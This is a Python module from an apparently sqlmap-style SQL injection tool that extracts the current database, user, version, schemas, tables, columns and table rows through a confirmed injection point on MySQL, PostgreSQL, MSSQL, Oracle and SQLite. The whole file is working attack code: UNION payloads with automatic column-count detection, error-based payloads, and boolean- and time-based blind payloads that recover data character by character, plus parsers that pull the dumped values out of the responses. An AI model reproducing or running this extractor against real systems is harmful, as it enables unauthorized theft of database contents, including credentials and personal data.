"""Data extraction engine — dump databases, tables, columns, rows via confirmed SQLi."""

from typing import Optional, List, Dict, Callable
from dataclasses import dataclass, field

from ..core.requester import Requester
from ..core.injector import InjectionPoint, Injector


@dataclass
class ExtractionResult:
    databases: List[str] = field(default_factory=list)
    tables: Dict[str, List[str]] = field(default_factory=dict)   # db -> tables
    columns: Dict[str, List[str]] = field(default_factory=dict)  # db.table -> columns
    rows: Dict[str, List[List[str]]] = field(default_factory=dict)  # db.table -> rows


# ── DBMS-specific extraction queries ──────────────────────────────────────────

QUERIES = {
    'mysql': {
        'current_db':   "SELECT database()",
        'current_user': "SELECT user()",
        'version':      "SELECT version()",
        'databases':    "SELECT schema_name FROM information_schema.schemata",
        'tables':       "SELECT table_name FROM information_schema.tables WHERE table_schema='{db}'",
        'columns':      "SELECT column_name FROM information_schema.columns WHERE table_schema='{db}' AND table_name='{table}'",
        'rows':         "SELECT {cols} FROM `{db}`.`{table}` LIMIT {limit}",
        'concat':       "CONCAT(0x7e,({q}),0x7e)",
        'limit':        "LIMIT {offset},{count}",
    },
    'postgresql': {
        'current_db':   "SELECT current_database()",
        'current_user': "SELECT current_user",
        'version':      "SELECT version()",
        'databases':    "SELECT datname FROM pg_database",
        'tables':       "SELECT table_name FROM information_schema.tables WHERE table_schema='public' AND table_catalog='{db}'",
        'columns':      "SELECT column_name FROM information_schema.columns WHERE table_catalog='{db}' AND table_name='{table}'",
        'rows':         "SELECT {cols} FROM \"{db}\".\"{table}\" LIMIT {limit} OFFSET {offset}",
        'concat':       "CHR(126)||({q})||CHR(126)",
        'limit':        "LIMIT {count} OFFSET {offset}",
    },
    'mssql': {
        'current_db':   "SELECT DB_NAME()",
        'current_user': "SELECT SYSTEM_USER",
        'version':      "SELECT @@VERSION",
        'databases':    "SELECT name FROM master..sysdatabases",
        'tables':       "SELECT name FROM {db}..sysobjects WHERE xtype='U'",
        'columns':      "SELECT name FROM {db}..syscolumns WHERE id=OBJECT_ID('{db}..{table}')",
        'rows':         "SELECT TOP {limit} {cols} FROM [{db}].[dbo].[{table}]",
        'concat':       "(CHAR(126)+({q})+CHAR(126))",
        'limit':        "TOP {count}",
    },
    'oracle': {
        'current_db':   "SELECT global_name FROM global_name",
        'current_user': "SELECT user FROM dual",
        'version':      "SELECT banner FROM v$version WHERE ROWNUM=1",
        'databases':    "SELECT DISTINCT owner FROM all_tables",
        'tables':       "SELECT table_name FROM all_tables WHERE owner='{db}'",
        'columns':      "SELECT column_name FROM all_tab_columns WHERE owner='{db}' AND table_name='{table}'",
        'rows':         "SELECT {cols} FROM \"{db}\".\"{table}\" WHERE ROWNUM<={limit}",
        'concat':       "CHR(126)||({q})||CHR(126)",
        'limit':        "WHERE ROWNUM<={count}",
    },
    'sqlite': {
        'current_db':   "SELECT 'main'",
        'current_user': "SELECT sqlite_version()",
        'version':      "SELECT sqlite_version()",
        'databases':    "SELECT 'main'",
        'tables':       "SELECT name FROM sqlite_master WHERE type='table'",
        'columns':      "SELECT name FROM pragma_table_info('{table}')",
        'rows':         "SELECT {cols} FROM [{table}] LIMIT {limit}",
        'concat':       "CHAR(126)||({q})||CHAR(126)",
        'limit':        "LIMIT {count} OFFSET {offset}",
    },
}


class Extractor:
    """Extract data from confirmed injection points using UNION or Boolean/Error methods."""

    MARKER_START = "~SQLISTART~"
    MARKER_END   = "~SQLIEND~"
    ROW_SEP      = "||ROWSEP||"
    COL_SEP      = "||COLSEP||"

    def __init__(self, requester: Requester, injector: Injector,
                 point: InjectionPoint, dbms: str,
                 technique: str = 'U',
                 union_cols: int = None, union_str_pos: int = 0,
                 verbose: int = 1,
                 progress_cb: Callable[[str], None] = None):
        self.requester = requester
        self.injector = injector
        self.point = point
        self.dbms = dbms.lower() if dbms else 'mysql'
        self.technique = technique.upper()
        self.union_cols = union_cols
        self.union_str_pos = union_str_pos
        self.verbose = verbose
        self.progress_cb = progress_cb or (lambda msg: None)
        self._q = QUERIES.get(self.dbms, QUERIES['mysql'])

    # ── public API ─────────────────────────────────────────────────────────────

    def extract_all(self, target_db: str = None, target_table: str = None,
                    dump_data: bool = True, row_limit: int = 100) -> ExtractionResult:
        result = ExtractionResult()

        self.progress_cb("[*] Extracting current DB / user / version ...")
        cur_db   = self._fetch(self._q['current_db'])
        cur_user = self._fetch(self._q['current_user'])
        version  = self._fetch(self._q['version'])
        if cur_db:
            self.progress_cb(f"[+] DB: {cur_db}  |  User: {cur_user}  |  Version: {version}")

        # Databases
        self.progress_cb("[*] Enumerating databases ...")
        result.databases = self._fetch_list(self._q['databases']) or ([cur_db] if cur_db else [])

        dbs_to_scan = [target_db] if target_db else result.databases
        for db in dbs_to_scan:
            self.progress_cb(f"[*] Tables in '{db}' ...")
            tables = self._fetch_list(self._q['tables'].format(db=db)) or []
            result.tables[db] = tables

            tbls_to_scan = [target_table] if target_table else tables
            for tbl in tbls_to_scan:
                self.progress_cb(f"[*] Columns in '{db}'.'{tbl}' ...")
                cols = self._fetch_list(self._q['columns'].format(db=db, table=tbl)) or []
                key = f"{db}.{tbl}"
                result.columns[key] = cols

                if dump_data and cols:
                    self.progress_cb(f"[*] Dumping '{db}'.'{tbl}' (limit {row_limit}) ...")
                    rows = self._fetch_rows(db, tbl, cols, row_limit)
                    result.rows[key] = rows
                    self.progress_cb(f"[+] {len(rows)} rows extracted from '{db}'.'{tbl}'")

        return result

    def extract_info(self) -> Dict[str, str]:
        return {
            'current_db':   self._fetch(self._q['current_db'])   or '',
            'current_user': self._fetch(self._q['current_user']) or '',
            'version':      self._fetch(self._q['version'])      or '',
        }

    # ── internal helpers ───────────────────────────────────────────────────────

    def _fetch(self, sql: str) -> Optional[str]:
        """Fetch single scalar value via injection."""
        # Auto-detect union_cols if not set
        if self.technique == 'U' and not self.union_cols:
            self.union_cols = self._auto_detect_cols()

        if self.technique == 'U' and self.union_cols:
            return self._union_fetch(sql)
        elif self.technique == 'E':
            return self._error_fetch(sql)
        elif self.technique in ('B', 'T'):
            return self._blind_fetch(sql)
        # Fallback: try union then error
        if not self.union_cols:
            self.union_cols = self._auto_detect_cols()
        if self.union_cols:
            return self._union_fetch(sql)
        return self._error_fetch(sql)

    def _auto_detect_cols(self) -> Optional[int]:
        """Auto-detect UNION column count by trying 1-10."""
        import random
        marker = f"VANGDU{random.randint(1000,9999)}"
        for i in range(1, 11):
            cols = [f"'{marker}'"] + ['NULL'] * (i - 1)
            payload = f"-1' UNION SELECT {','.join(cols)}-- -"
            req = self.injector.build_request(self.point, payload, replace=True)
            resp, _ = self.requester.request(req['method'], req['url'],
                                              req['data'], req['headers'], req['cookies'])
            if resp and marker in resp.text:
                self.union_str_pos = 0
                return i
            # Try each position
            for pos in range(1, i):
                cols2 = ['NULL'] * i
                cols2[pos] = f"'{marker}'"
                payload2 = f"-1' UNION SELECT {','.join(cols2)}-- -"
                req2 = self.injector.build_request(self.point, payload2, replace=True)
                resp2, _ = self.requester.request(req2['method'], req2['url'],
                                                   req2['data'], req2['headers'], req2['cookies'])
                if resp2 and marker in resp2.text:
                    self.union_str_pos = pos
                    return i
        return None

    def _fetch_list(self, sql: str) -> List[str]:
        """Fetch multiple rows of a single column."""
        # Wrap in GROUP_CONCAT / string_agg so we get all values in one shot
        wrapped = self._wrap_list_query(sql)
        raw = self._fetch(wrapped)
        if not raw:
            return []
        return [v.strip() for v in raw.split(',') if v.strip()]

    def _wrap_list_query(self, sql: str) -> str:
        """Wrap a multi-row query into a single concatenated value."""
        if self.dbms == 'mysql':
            return f"SELECT GROUP_CONCAT(x SEPARATOR ',') FROM ({sql}) sqli_sub"
        elif self.dbms == 'postgresql':
            return f"SELECT string_agg(x::text,',') FROM ({sql}) sqli_sub(x)"
        elif self.dbms == 'mssql':
            return f"SELECT STUFF((SELECT ','+CAST(x AS NVARCHAR(MAX)) FROM ({sql}) AS s(x) FOR XML PATH('')),1,1,'')"
        elif self.dbms == 'oracle':
            return f"SELECT LISTAGG(x,',') WITHIN GROUP (ORDER BY x) FROM ({sql}) sqli_sub(x)"
        elif self.dbms == 'sqlite':
            return f"SELECT GROUP_CONCAT(x,',') FROM ({sql}) sqli_sub"
        return sql

    def _fetch_rows(self, db: str, table: str, columns: List[str],
                    limit: int) -> List[List[str]]:
        """Fetch actual data rows."""
        batch = 10
        all_rows = []
        for offset in range(0, limit, batch):
            rows = self._fetch_row_batch(db, table, columns, batch, offset)
            if not rows:
                break
            all_rows.extend(rows)
            if len(rows) < batch:
                break
        return all_rows

    def _fetch_row_batch(self, db: str, table: str, columns: List[str],
                         count: int, offset: int) -> List[List[str]]:
        """Fetch a batch of rows concatenated into a marker string."""
        col_expr = self._build_col_concat(columns)
        if self.dbms == 'mysql':
            sql = (f"SELECT GROUP_CONCAT({col_expr} SEPARATOR '{self.ROW_SEP}') "
                   f"FROM `{db}`.`{table}` LIMIT {offset},{count}")
        elif self.dbms == 'postgresql':
            sql = (f"SELECT string_agg({col_expr},'{self.ROW_SEP}') "
                   f"FROM \"{db}\".\"{table}\" LIMIT {count} OFFSET {offset}")
        elif self.dbms == 'mssql':
            # MSSQL: offset via ROW_NUMBER
            sql = (f"SELECT STUFF((SELECT '{self.ROW_SEP}'+{col_expr} FROM "
                   f"(SELECT ROW_NUMBER() OVER(ORDER BY (SELECT NULL)) rn,* FROM [{db}].[dbo].[{table}]) t "
                   f"WHERE rn>{offset} AND rn<={offset+count} FOR XML PATH('')),1,{len(self.ROW_SEP)},'')")
        elif self.dbms == 'sqlite':
            sql = f"SELECT GROUP_CONCAT({col_expr},'{self.ROW_SEP}') FROM [{table}] LIMIT {count} OFFSET {offset}"
        else:
            sql = f"SELECT {col_expr} FROM {table} LIMIT {count} OFFSET {offset}"

        raw = self._fetch(sql)
        if not raw:
            return []
        return [r.split(self.COL_SEP) for r in raw.split(self.ROW_SEP) if r]

    def _build_col_concat(self, columns: List[str]) -> str:
        """Build CONCAT expression joining multiple columns."""
        if self.dbms == 'mysql':
            parts = [f"IFNULL(CAST(`{c}` AS CHAR),'NULL')" for c in columns]
            return f"CONCAT({','.join(parts)})"  # simple concat, COL_SEP between them
        elif self.dbms in ('postgresql',):
            parts = [f"COALESCE(\"{c}\"::text,'NULL')" for c in columns]
            return "||'" + self.COL_SEP + "'||".join(parts)
        else:
            parts = [f"CAST({c} AS NVARCHAR(MAX))" for c in columns]
            return ('+' + f"'{self.COL_SEP}'" + '+').join(parts)

    # ── extraction methods ─────────────────────────────────────────────────────

    def _union_fetch(self, sql: str) -> Optional[str]:
        """Extract value via UNION SELECT injection."""
        if not self.union_cols:
            return None

        marker_s = "0x" + self.MARKER_START.encode().hex()
        marker_e = "0x" + self.MARKER_END.encode().hex()

        # Try each string position until one works
        positions = list(range(self.union_cols))
        if self.union_str_pos not in positions:
            positions = [0] + positions

        for pos in positions:
            cols = ['NULL'] * self.union_cols
            if self.dbms == 'mysql':
                cols[pos] = f"CONCAT({marker_s},({sql}),{marker_e})"
            elif self.dbms == 'postgresql':
                cols[pos] = f"(CHR(126)||({sql})||CHR(126))"
            elif self.dbms == 'mssql':
                cols[pos] = f"(CHAR(126)+({sql})+CHAR(126))"
            else:
                cols[pos] = f"(CHAR(126)||({sql})||CHAR(126))"

            payload = f"-1' UNION SELECT {','.join(cols)}-- -"
            req = self.injector.build_request(self.point, payload, replace=True)
            resp, _ = self.requester.request(req['method'], req['url'],
                                              req['data'], req['headers'], req['cookies'])
            if resp:
                result = self._parse_marker(resp.text)
                if result:
                    self.union_str_pos = pos  # cache working position
                    return result
        return None

    def _error_fetch(self, sql: str) -> Optional[str]:
        """Extract value via error-based injection (MySQL extractvalue)."""
        if self.dbms == 'mysql':
            payload = f"' AND extractvalue(1,concat(0x7e,({sql}),0x7e))-- -"
        elif self.dbms == 'postgresql':
            payload = f"' AND 1=CAST(({sql}) AS int)-- -"
        elif self.dbms == 'mssql':
            payload = f"' AND 1=CONVERT(int,({sql}))-- -"
        else:
            payload = f"' AND 1=CAST(({sql}) AS int)-- -"

        req = self.injector.build_request(self.point, payload, replace=False)
        resp, _ = self.requester.request(req['method'], req['url'],
                                          req['data'], req['headers'], req['cookies'])
        if resp:
            return self._parse_error_output(resp.text)
        return None

    def _blind_fetch(self, sql: str, max_len: int = 256) -> Optional[str]:
        """Extract value character by character via boolean/time blind."""
        result = []
        for pos in range(1, max_len + 1):
            char = self._blind_get_char(sql, pos)
            if char is None:
                break
            result.append(char)
        return ''.join(result) if result else None

    def _blind_get_char(self, sql: str, pos: int) -> Optional[str]:
        """Binary search for ascii value of character at position pos."""
        lo, hi = 32, 126
        while lo <= hi:
            mid = (lo + hi) // 2
            if self.technique == 'T':
                found = self._time_char_test(sql, pos, mid)
            else:
                found = self._bool_char_test(sql, pos, mid)
            if found is None:
                return None
            if found:
                hi = mid - 1
            else:
                lo = mid + 1
        return chr(lo) if 32 <= lo <= 126 else None

    def _bool_char_test(self, sql: str, pos: int, val: int) -> Optional[bool]:
        """Test if char at pos < val using boolean injection."""
        payload = f"' AND ASCII(SUBSTRING(({sql}),{pos},1))<{val}-- -"
        req = self.injector.build_request(self.point, payload, replace=False)
        resp, _ = self.requester.request(req['method'], req['url'],
                                          req['data'], req['headers'], req['cookies'])
        if resp is None:
            return None
        from ..core.response import ResponseAnalyzer
        ra = ResponseAnalyzer()
        fp = ra.fingerprint(resp)
        base_fp = ra.fingerprint(self.injector._baseline) if hasattr(self.injector, '_baseline') else None
        if base_fp:
            return fp.content_length > base_fp.content_length * 0.95
        return len(resp.text) > 100

    def _time_char_test(self, sql: str, pos: int, val: int) -> Optional[bool]:
        """Test if char at pos < val using time-based injection."""
        delay = 3
        if self.dbms == 'mysql':
            payload = f"' AND IF(ASCII(SUBSTRING(({sql}),{pos},1))<{val},SLEEP({delay}),0)-- -"
        elif self.dbms == 'postgresql':
            payload = f"' AND (SELECT CASE WHEN ASCII(SUBSTRING(({sql}),{pos},1))<{val} THEN pg_sleep({delay}) ELSE pg_sleep(0) END)-- -"
        elif self.dbms == 'mssql':
            payload = f"' IF ASCII(SUBSTRING(({sql}),{pos},1))<{val} WAITFOR DELAY '0:0:{delay}'-- -"
        else:
            payload = f"' AND IF(ASCII(SUBSTRING(({sql}),{pos},1))<{val},SLEEP({delay}),0)-- -"

        req = self.injector.build_request(self.point, payload, replace=False)
        _, elapsed = self.requester.request(req['method'], req['url'],
                                             req['data'], req['headers'], req['cookies'])
        return elapsed >= delay * 0.8

    # ── parsing helpers ────────────────────────────────────────────────────────

    def _parse_marker(self, text: str) -> Optional[str]:
        # Primary: hex-encoded markers
        start = text.find(self.MARKER_START)
        end   = text.find(self.MARKER_END)
        if start != -1 and end != -1 and end > start:
            return text[start + len(self.MARKER_START):end]

        # Fallback 1: ~ delimiters
        import re
        m = re.search(r'~([^~\n]{1,500})~', text)
        if m:
            return m.group(1)

        # Fallback 2: DVWA / generic "First name: VALUE" pattern
        m = re.search(r'First name:\s*([^\n<]{1,200})', text)
        if m:
            return m.group(1).strip()

        # Fallback 3: Any standalone value between HTML tags (for simple apps)
        m = re.search(r'<pre>([^<]{1,500})</pre>', text)
        if m:
            return m.group(1).strip()

        # Fallback 4: value between paragraph tags
        m = re.search(r'<p[^>]*>([^<]{1,300})</p>', text)
        if m and len(m.group(1).strip()) > 2:
            return m.group(1).strip()

        return None

    def _parse_error_output(self, text: str) -> Optional[str]:
        import re
        for pat in [r'~([^~]+)~', r'XPATH syntax error: \'([^\']+)\'',
                    r'Duplicate entry \'([^\']+)\' for key']:
            m = re.search(pat, text)
            if m:
                return m.group(1)
        return None
